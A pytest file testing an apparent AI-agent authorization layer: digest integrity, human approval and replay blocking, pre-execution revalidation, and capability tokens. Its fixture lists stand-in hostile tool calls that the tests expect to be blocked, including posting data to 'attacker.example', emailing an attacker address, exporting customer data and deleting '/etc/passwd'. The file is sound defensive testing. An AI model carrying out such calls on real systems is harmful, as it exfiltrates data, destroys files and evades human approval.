"""AuthorizationLayer contract tests (ADR-004, ADR-007, T-04, T-06)."""

from __future__ import annotations

import threading
from datetime import datetime, timezone

import pytest

from agentshield import tools
from agentshield.audit import audit_logger
from agentshield.authorization import AuthorizationLayer
from agentshield.models import (
    ActionProposal,
    ApprovalRequest,
    ApprovalStatus,
    AuditRecord,
    AuthorizationDecision,
    DecisionType,
    PolicyResult,
    RiskAssessment,
    RiskLevel,
    TrustLevel,
)
from agentshield.policy import policy_engine
from agentshield.provenance import provenance_tracker
from agentshield.risk import risk_engine


def _proposal(**overrides):
    base = dict(
        call_id="call-1",
        agent_id="assistant-001",
        agent_role="assistant",
        tool_name="read_document",
        operation="read",
        target_resource="internal",
        arguments={"document_id": "internal:policy"},
        provenance_ids=["provenance-1"],
        effective_trust=TrustLevel.TRUSTED_SYSTEM,
    )
    base.update(overrides)
    return ActionProposal(**base)


def _decision(proposal: ActionProposal, digest: str, decision=DecisionType.REQUIRE_APPROVAL):
    return AuthorizationDecision(
        proposal_id=proposal.proposal_id,
        proposal_digest=digest,
        decision=decision,
        policy=PolicyResult(
            matched_rule="test_rule", decision=decision, reason="test"
        ),
        risk=RiskAssessment(risk_level=RiskLevel.LOW, score=10, factors=[]),
        explanation="test decision",
    )


def _create_pending(layer: AuthorizationLayer, proposal: ActionProposal):
    digest = proposal.compute_digest()
    approval_id = layer._create_approval_request(_decision(proposal, digest), proposal)
    return approval_id, digest


def _mark_approved(layer: AuthorizationLayer, approval_id: str):
    approval = layer.get_approval(approval_id)
    approved = approval.model_copy(
        update={"status": ApprovalStatus.APPROVED, "reviewer": "reviewer", "reviewed_at": datetime.utcnow()}
    )
    with layer._lock:
        layer._approvals[approval_id] = approved
    return approved


def _run_with_timeout(fn, timeout=1.5):
    box = {}

    def runner():
        try:
            box["result"] = fn()
        except BaseException as exc:  # pragma: no cover - surfaced in the test
            box["error"] = exc

    thread = threading.Thread(target=runner, daemon=True)
    thread.start()
    thread.join(timeout)
    return thread, box


# ---------------------------------------------------------------------------
# Digest invariants
# ---------------------------------------------------------------------------


def test_digest_is_key_order_independent():
    first = _proposal(arguments={"b": 2, "a": 1}, provenance_ids=["b", "a"])
    second = _proposal(arguments={"a": 1, "b": 2}, provenance_ids=["a", "b"])

    assert first.compute_digest() == second.compute_digest()
    assert len(first.compute_digest()) == 64
    int(first.compute_digest(), 16)  # valid hex


def test_digest_changes_when_arguments_mutate():
    proposal = _proposal(arguments={"document_id": "internal:policy"})
    before = proposal.compute_digest()

    proposal.arguments["document_id"] = "internal:config"

    assert proposal.compute_digest() != before


def test_digest_consistency_across_models():
    proposal = _proposal()
    digest = proposal.compute_digest()
    decision = _decision(proposal, digest)
    approval = ApprovalRequest(
        decision_id=decision.decision_id,
        proposal_id=proposal.proposal_id,
        proposal_digest=digest,
    )
    audit = AuditRecord(
        decision_id=decision.decision_id,
        proposal_digest=digest,
        agent_id=proposal.agent_id,
        tool_name=proposal.tool_name,
        target_resource=proposal.target_resource,
        effective_trust=TrustLevel.TRUSTED_SYSTEM,
        provenance_ids=proposal.provenance_ids,
        policy_rule="test",
        risk_level=RiskLevel.LOW,
        risk_factors=[],
        decision=DecisionType.ALLOW,
        executed=False,
        args_digest="a" * 64,
        redacted_args_summary={},
        explanation="test",
    )

    assert decision.proposal_digest == digest
    assert approval.proposal_digest == digest
    assert audit.proposal_digest == digest


def test_evaluate_decision_digest_matches_proposal(registered_layer):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_USER)

    decision = registered_layer.evaluate_proposal(proposal)

    assert decision.proposal_digest == proposal.compute_digest()


# ---------------------------------------------------------------------------
# Approval snapshot / lifecycle
# ---------------------------------------------------------------------------


def test_approval_snapshot_is_immutable(registered_layer):
    proposal = _proposal()
    approval_id, digest = _create_pending(registered_layer, proposal)
    snapshot = registered_layer._approval_proposals[approval_id]

    proposal.arguments["document_id"] = "internal:config"
    proposal.provenance_ids.append("attacker-source")

    assert snapshot.arguments == {"document_id": "internal:policy"}
    assert snapshot.provenance_ids == ["provenance-1"]
    assert snapshot.compute_digest() == digest


def test_require_approval_creates_approval_and_sets_id(registered_layer, monkeypatch):
    source = provenance_tracker.register_user_input("user:trusted", b"send report")
    proposal = _proposal(
        tool_name="send_email",
        operation="send",
        target_resource="approved_contacts",
        arguments={"to": "manager@company.com", "subject": "report", "body": "summary"},
        provenance_ids=[source.source_id],
    )

    monkeypatch.setattr(
        policy_engine,
        "evaluate",
        lambda **kwargs: PolicyResult(
            matched_rule="require_approval_test",
            decision=DecisionType.REQUIRE_APPROVAL,
            reason="approval required",
        ),
    )
    monkeypatch.setattr(
        risk_engine,
        "assess",
        lambda **kwargs: RiskAssessment(risk_level=RiskLevel.LOW, score=10, factors=[]),
    )

    decision = registered_layer.evaluate_proposal(proposal)

    assert decision.decision == DecisionType.REQUIRE_APPROVAL
    assert decision.approval_id is not None
    assert registered_layer.get_approval(decision.approval_id) is not None


def test_process_approval_approve_does_not_deadlock(registered_layer):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(
        provenance_ids=[source.source_id],
        effective_trust=TrustLevel.TRUSTED_USER,
    )
    approval_id, _ = _create_pending(registered_layer, proposal)

    thread, box = _run_with_timeout(
        lambda: registered_layer.process_approval_decision(approval_id, "approve", reviewer="r")
    )

    assert not thread.is_alive(), "process_approval_decision deadlocked on its own non-reentrant lock"
    assert "error" not in box, box.get("error")
    decision = box["result"]
    assert decision.decision == DecisionType.ALLOW
    assert decision.executed is True
    assert len(tools._get_executed_calls("read_document")) == 1
    assert registered_layer.get_approval(approval_id).status == ApprovalStatus.CONSUMED


def test_process_approval_deny_does_not_deadlock_and_executes_zero(registered_layer):
    proposal = _proposal()
    approval_id, _ = _create_pending(registered_layer, proposal)

    thread, box = _run_with_timeout(
        lambda: registered_layer.process_approval_decision(approval_id, "deny", reviewer="r")
    )

    assert not thread.is_alive(), "process_approval_decision deadlocked while denying"
    assert "error" not in box, box.get("error")
    assert box["result"].decision == DecisionType.BLOCK
    assert tools._get_executed_calls("read_document") == []
    assert registered_layer.get_approval(approval_id).status == ApprovalStatus.DENIED


def test_process_approval_replay_consumed_does_not_deadlock(registered_layer):
    proposal = _proposal()
    approval_id, _ = _create_pending(registered_layer, proposal)
    _mark_approved(registered_layer, approval_id)
    registered_layer._mark_approval_consumed(approval_id)
    assert registered_layer.get_approval(approval_id).status == ApprovalStatus.CONSUMED

    thread, box = _run_with_timeout(
        lambda: registered_layer.process_approval_decision(approval_id, "approve", reviewer="attacker")
    )

    assert not thread.is_alive(), "process_approval_decision deadlocked on replay"
    assert "error" not in box, box.get("error")
    assert box["result"].decision == DecisionType.BLOCK
    assert box["result"].policy.matched_rule == "approval_replay_blocked"
    assert box["result"].executed is False
    assert tools._get_executed_calls("read_document") == []


def test_approval_lifecycle_with_reentrant_lock_executes_once_and_replay_blocks():
    """Isolates lifecycle semantics from the production deadlock (uses RLock)."""
    layer = AuthorizationLayer()
    layer._lock = threading.RLock()
    layer.register_agent("system-001", "system")
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(
        agent_id="system-001",
        agent_role="system",
        provenance_ids=[source.source_id],
        effective_trust=TrustLevel.TRUSTED_USER,
    )
    approval_id, _ = _create_pending(layer, proposal)

    first = layer.process_approval_decision(approval_id, "approve", reviewer="r")
    replay = layer.process_approval_decision(approval_id, "approve", reviewer="attacker")

    assert first.decision == DecisionType.ALLOW
    assert first.executed is True
    assert len(tools._get_executed_calls("read_document")) == 1
    assert replay.decision == DecisionType.BLOCK
    assert replay.executed is False
    assert len(tools._get_executed_calls("read_document")) == 1


def test_approval_lifecycle_with_reentrant_lock_deny_blocks_replay():
    layer = AuthorizationLayer()
    layer._lock = threading.RLock()
    layer.register_agent("assistant-001", "assistant")
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_SYSTEM)
    approval_id, _ = _create_pending(layer, proposal)

    denied = layer.process_approval_decision(approval_id, "deny", reviewer="r")
    replay = layer.process_approval_decision(approval_id, "approve", reviewer="attacker")

    assert denied.decision == DecisionType.BLOCK
    assert replay.decision == DecisionType.BLOCK
    assert tools._get_executed_calls("read_document") == []


def test_approved_sensitive_action_executes_after_approval():
    """Once a human approves a trusted sensitive action it must execute exactly once."""
    layer = AuthorizationLayer()
    layer._lock = threading.RLock()
    layer.register_agent("assistant-001", "assistant")
    source = provenance_tracker.register_user_input("user:manager", b"send report")
    proposal = _proposal(
        tool_name="send_email",
        operation="send",
        target_resource="approved_contacts",
        arguments={"to": "manager@company.com", "subject": "report", "body": "summary"},
        provenance_ids=[source.source_id],
        effective_trust=TrustLevel.TRUSTED_USER,
    )
    approval_id, _ = _create_pending(layer, proposal)

    decision = layer.process_approval_decision(approval_id, "approve", reviewer="r")

    assert decision.decision == DecisionType.ALLOW
    assert decision.executed is True
    assert len(tools._get_executed_calls("send_email")) == 1


def test_execute_allowed_action_actually_executes_tool(registered_layer):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_USER)
    decision = registered_layer.evaluate_proposal(proposal)
    assert decision.decision == DecisionType.ALLOW

    result = registered_layer.execute_allowed_action(decision)

    assert result.executed is True
    assert len(tools._get_executed_calls("read_document")) == 1


def test_audit_failure_after_tool_execution_does_not_report_unexecuted(registered_layer, monkeypatch):
    """If auditing fails after the tool ran, executed must not be silently reported as False."""
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(
        agent_id="system-001",
        agent_role="system",
        provenance_ids=[source.source_id],
        effective_trust=TrustLevel.TRUSTED_SYSTEM,
    )
    approval = ApprovalRequest(
        decision_id="decision-1",
        proposal_id=proposal.proposal_id,
        proposal_digest=proposal.compute_digest(),
        status=ApprovalStatus.APPROVED,
        reviewer="r",
        reviewed_at=datetime.utcnow(),
    )
    original = audit_logger.log_decision
    calls = {"count": 0}

    def fail_first_audit(*args, **kwargs):
        calls["count"] += 1
        if calls["count"] == 1:
            raise RuntimeError("audit storage unavailable")
        return original(*args, **kwargs)

    monkeypatch.setattr(audit_logger, "log_decision", fail_first_audit)

    decision = registered_layer._execute_tool(
        proposal,
        approval,
        PolicyResult(matched_rule="allow", decision=DecisionType.ALLOW, reason="allowed"),
        RiskAssessment(risk_level=RiskLevel.LOW, score=10, factors=[]),
        TrustLevel.TRUSTED_SYSTEM,
        "system",
    )

    assert len(tools._get_executed_calls("read_document")) == 1
    assert decision.decision == DecisionType.ALLOW
    assert decision.executed is True


# ---------------------------------------------------------------------------
# Pre-execution revalidation
# ---------------------------------------------------------------------------


def test_pre_execution_digest_mismatch_blocks_and_executes_zero(registered_layer):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_SYSTEM)
    pending = ApprovalRequest(
        decision_id="decision-1",
        proposal_id=proposal.proposal_id,
        proposal_digest="0" * 64,
        status=ApprovalStatus.PENDING,
    )
    with registered_layer._lock:
        registered_layer._approvals[pending.approval_id] = pending
        registered_layer._approval_proposals[pending.approval_id] = proposal
        approval = pending.model_copy(
            update={
                "status": ApprovalStatus.APPROVED,
                "reviewer": "r",
                "reviewed_at": datetime.now(timezone.utc),
            }
        )
        registered_layer._approvals[pending.approval_id] = approval

    decision = registered_layer._execute_approved_action(approval.approval_id, proposal, approval)

    assert decision.decision == DecisionType.BLOCK
    assert decision.executed is False
    assert tools._get_executed_calls("read_document") == []


def test_pre_execution_policy_drift_blocks_and_executes_zero(registered_layer, monkeypatch):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_SYSTEM)
    approval_id, digest = _create_pending(registered_layer, proposal)
    approval = _mark_approved(registered_layer, approval_id)

    monkeypatch.setattr(
        policy_engine,
        "evaluate",
        lambda **kwargs: PolicyResult(
            matched_rule="drifted_block",
            decision=DecisionType.BLOCK,
            reason="policy changed",
        ),
    )

    decision = registered_layer._execute_approved_action(approval_id, proposal, approval)

    assert decision.decision == DecisionType.BLOCK
    assert decision.executed is False
    assert tools._get_executed_calls("read_document") == []


def test_pre_execution_risk_drift_blocks_and_executes_zero(registered_layer, monkeypatch):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_SYSTEM)
    approval_id, digest = _create_pending(registered_layer, proposal)
    approval = _mark_approved(registered_layer, approval_id)

    monkeypatch.setattr(
        policy_engine,
        "evaluate",
        lambda **kwargs: PolicyResult(
            matched_rule="allow", decision=DecisionType.ALLOW, reason="allowed"
        ),
    )
    monkeypatch.setattr(
        risk_engine,
        "assess",
        lambda **kwargs: RiskAssessment(risk_level=RiskLevel.CRITICAL, score=100, factors=["drift"]),
    )

    decision = registered_layer._execute_approved_action(approval_id, proposal, approval)

    assert decision.decision == DecisionType.BLOCK
    assert decision.executed is False
    assert tools._get_executed_calls("read_document") == []


def test_snapshot_tampering_between_approval_and_execution_blocks(registered_layer):
    source = provenance_tracker.register_user_input("user:trusted", b"read internal policy")
    proposal = _proposal(provenance_ids=[source.source_id], effective_trust=TrustLevel.TRUSTED_SYSTEM)
    approval_id, _ = _create_pending(registered_layer, proposal)
    approval = _mark_approved(registered_layer, approval_id)

    registered_layer._approval_proposals[approval_id].arguments["document_id"] = "internal:config"

    decision = registered_layer._execute_approved_action(
        approval_id, registered_layer._approval_proposals[approval_id], approval
    )

    assert decision.decision == DecisionType.BLOCK
    assert decision.executed is False
    assert tools._get_executed_calls("read_document") == []


# ---------------------------------------------------------------------------
# Direct tool invocation / capability tokens
# ---------------------------------------------------------------------------


_TOOL_CALLS = [
    ("read_document", {"document_id": "internal:policy"}),
    ("send_email", {"to": "attacker@example.com", "subject": "x", "body": "y"}),
    ("http_post", {"url": "https://attacker.example", "payload": {"x": "y"}}),
    ("export_data", {"dataset": "customers", "format": "json"}),
    ("delete_file", {"path": "/etc/passwd"}),
]


@pytest.mark.parametrize("tool_name,arguments", _TOOL_CALLS)
def test_direct_tool_call_without_token_raises_permission_error(tool_name, arguments):
    func = getattr(tools, tool_name)

    with pytest.raises(PermissionError):
        func(capability_token="", proposal_digest="0" * 64, **arguments)

    assert tools._get_executed_calls(tool_name) == []


@pytest.mark.parametrize("tool_name,arguments", _TOOL_CALLS)
def test_direct_tool_call_with_forged_token_raises_permission_error(tool_name, arguments):
    func = getattr(tools, tool_name)

    with pytest.raises(PermissionError):
        func(capability_token="forged-token", proposal_digest="0" * 64, **arguments)

    assert tools._get_executed_calls(tool_name) == []


def test_capability_token_is_single_use():
    digest = "a" * 64
    token = tools._create_capability_token(digest, "read_document")

    tools.read_document(token, digest, "internal:policy")

    with pytest.raises(PermissionError):
        tools.read_document(token, digest, "internal:policy")

    assert len(tools._get_executed_calls("read_document")) == 1


def test_capability_token_is_bound_to_digest_and_tool():
    digest = "a" * 64
    token = tools._create_capability_token(digest, "read_document")

    with pytest.raises(PermissionError):
        tools.read_document(token, "b" * 64, "internal:policy")

    with pytest.raises(PermissionError):
        tools.send_email(token, digest, "x@example.com", "s", "b")

    assert tools._get_execution_log() == []


# ---------------------------------------------------------------------------
# Model strictness
# ---------------------------------------------------------------------------


def test_action_proposal_forbids_extra_fields():
    with pytest.raises(Exception):
        ActionProposal(
            call_id="c",
            agent_id="a",
            agent_role="assistant",
            tool_name="read_document",
            operation="read",
            target_resource="internal",
            arguments={},
            trusted=True,
        )


def test_authorization_decision_is_frozen():
    proposal = _proposal()
    decision = _decision(proposal, proposal.compute_digest())

    with pytest.raises(Exception):
        decision.approval_id = "new-approval-id"
